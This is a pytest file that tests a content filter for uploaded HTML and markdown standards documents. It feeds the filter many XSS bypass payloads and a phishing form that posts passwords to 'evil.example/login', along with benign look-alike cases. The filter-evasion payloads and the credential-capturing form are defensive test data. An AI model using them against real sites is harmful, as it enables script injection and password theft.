"""Standards uploads: active content is judged by how a browser and markdown-it parse the file (tester cases v10-v14)."""

import pytest

from app.api.v1.catalog import _active_content

P = "<html><body><h1>TLS standard</h1><p>All endpoints must use TLS 1.2 or higher and managed identities.</p>{}</body></html>"
MD = "# TLS standard\n\nAll endpoints must use TLS 1.2 or higher and managed identities.\n\n{}\n"
SVG64 = "PHN2ZyB4bWxucz0naHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmcnIG9ubG9hZD0nYWxlcnQoMSknLz4="
ICON = "data:image/svg+xml;base64,PHN2ZyB4bWxucz0naHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmcnIHdpZHRoPScxNicgaGVpZ2h0PScxNic+PGNpcmNsZSBjeD0nOCcgY3k9JzgnIHI9JzYnLz48L3N2Zz4="
cases = [
    ("H0_clean_html", "c.html", P.format(""), "accept"),
    ("M0_clean_md", "c.md", MD.format(""), "accept"),
    ("H10_script_tag", "t.html", P.format("<script>alert(document.domain)</script>"), "reject"),
    ("H7_uppercase_HTM_script", "s.HTM", P.format("<SCRIPT>alert(1)</SCRIPT>"), "reject"),
    ("H1_entity_js_link", "a.html", P.format('<a href="&#106;avascript:alert(document.domain)">details</a>'), "reject"),
    ("H2_tab_entity_js_link", "b.html", P.format('<a href="java&#x09;script:alert(1)">details</a>'), "reject"),
    ("H9_svg_onload_in_html", "o.html", P.format("<svg/onload=alert(1)>"), "reject"),
    ("H3_data_uri_link", "d.html", P.format('<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">details</a>'), "reject"),
    ("H4_meta_refresh", "m.html", P.format('<meta http-equiv="refresh" content="0;url=https://evil.example">'), "reject"),
    (
        "H5_base_and_form",
        "f.html",
        P.format('<base href="https://evil.example/"><form action="https://evil.example/login"><input type="password" name="p"></form>'),
        "reject",
    ),
    ("H6_frame_applet", "g.html", P.format('<frameset><frame src="https://evil.example"></frameset><applet code="X.class"></applet>'), "reject"),
    ("H8_markdown_raw_script", "s.md", MD.format("<script>alert(1)</script>"), "reject"),
    ("M1_md_js_link", "l.md", MD.format("[details](javascript:alert(1))"), "reject"),
    ("M2_md_iframe", "i.md", MD.format('<iframe src="https://evil.example"></iframe>'), "reject"),
    ("M3_md_details_ontoggle", "dt.md", MD.format("<details open ontoggle=alert(1)>x</details>"), "reject"),
    ("M4_md_meta_refresh_reversed", "mr.md", MD.format('<meta content="0;url=https://evil.example" http-equiv="Refresh">'), "reject"),
    ("N1_dotmarkdown_raw_script", "s.markdown", MD.format("<script>alert(1)</script>"), "reject"),
    ("N2_utf16_bom_html_script", "u.html", "UTF16LEBOM", "reject"),
    ("N2b_utf16be_bom_html_script", "ub.html", "UTF16BEBOM", "reject"),
    ("N2c_utf16_nobom_html_script", "un.html", "UTF16LENOBOM", "reject"),
    ("N3_data_svg_link", "sv.html", P.format(f'<a href="data:image/svg+xml;base64,{SVG64}">diagram</a>'), "reject"),
    (
        "FP1_md_javascript_language",
        "fp1.md",
        "# Approved languages\n\n- Java: 17 or later\n- JavaScript: ES2022 or later, TypeScript preferred\n- Python: 3.11 or later\n",
        "accept",
    ),
    (
        "FP2_md_inline_code",
        "fp2.md",
        "# Web application security\n\n- Every `<form>` that changes state must carry a CSRF token.\n- Never use inline `<script>` blocks; use CSP nonces instead.\n",
        "accept",
    ),
    (
        "FP3_html_escaped_code",
        "fp3.html",
        P.format("<p>Every &lt;form&gt; that changes state must carry a CSRF token. Never use inline &lt;script&gt; blocks.</p>"),
        "accept",
    ),
    ("FP4_html_javascript_prose", "fp4.html", P.format("<p>JavaScript: ES2022 or later; TypeScript preferred.</p>"), "accept"),
    (
        "FP5_md_fenced_code",
        "fp5.md",
        '# CSRF\n\nExample:\n\n```html\n<form method="post" action="/transfer">\n  <input type="hidden" name="csrf" value="...">\n</form>\n```\n',
        "accept",
    ),
    (
        "FP6_md_indented_code",
        "fp6.md",
        '# CSRF\n\nExample of a compliant form:\n\n    <form method="post" action="/transfer">\n      <input type="hidden" name="csrf" value="...">\n    </form>\n\nEvery state-changing form must carry a token.\n',
        "accept",
    ),
    ("FP7_md_backslash_escaped", "fp7.md", "# Web security\n\nNever use inline \\<script> blocks; use CSP nonces instead.\n", "accept"),
    ("FP8_html_svg_icon_img", "fp8.html", P.format(f'<p><img src="{ICON}" alt="status icon"> Compliant</p>'), "accept"),
    ("B1_quoted_gt_hides_href", "b1.html", P.format('<a title=">" href="javascript:alert(1)">details</a>'), "reject"),
    ("B2_quoted_gt_hides_onerror", "b2.html", P.format('<img title=">" src="x" onerror="alert(1)">'), "reject"),
    (
        "B3_svg_animate_values",
        "b3.html",
        P.format('<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text x="20" y="20">click me</text></a></svg>'),
        "reject",
    ),
    (
        "B4_svg_set_to",
        "b4.html",
        P.format('<svg><a><set attributeName="href" to="javascript:alert(1)"/><text x="20" y="20">click me</text></a></svg>'),
        "reject",
    ),
    ("B5_meta_refresh_entity", "b5.html", P.format('<meta http-equiv="&#x72;efresh" content="0;url=https://evil.example">'), "reject"),
    ("B6_md_fake_fence_in_html_block", "b6.md", "# TLS standard\n\n<div>\n~~~\n<img src=x onerror=alert(1)>\n~~~\n</div>\n", "reject"),
    ("B7_md_backticks_in_attr", "b7.md", MD.format('<img src="`" onerror="alert(1)" title="`">'), "reject"),
]


@pytest.mark.parametrize("name,fname,body,expect", cases, ids=[c[0] for c in cases])
def test_active_content_matches_parsing(name, fname, body, expect):
    if body.startswith("UTF16"):
        doc = P.format("<script>alert(1)</script>")
        data = {
            "UTF16LEBOM": ("\ufeff" + doc).encode("utf-16-le"),
            "UTF16BEBOM": ("\ufeff" + doc).encode("utf-16-be"),
            "UTF16LENOBOM": doc.encode("utf-16-le"),
        }[body]
    else:
        data = body.encode()
    ext = fname.rsplit(".", 1)[1].lower()
    assert _active_content(data, markdown=ext in ("md", "markdown")) is (expect == "reject")
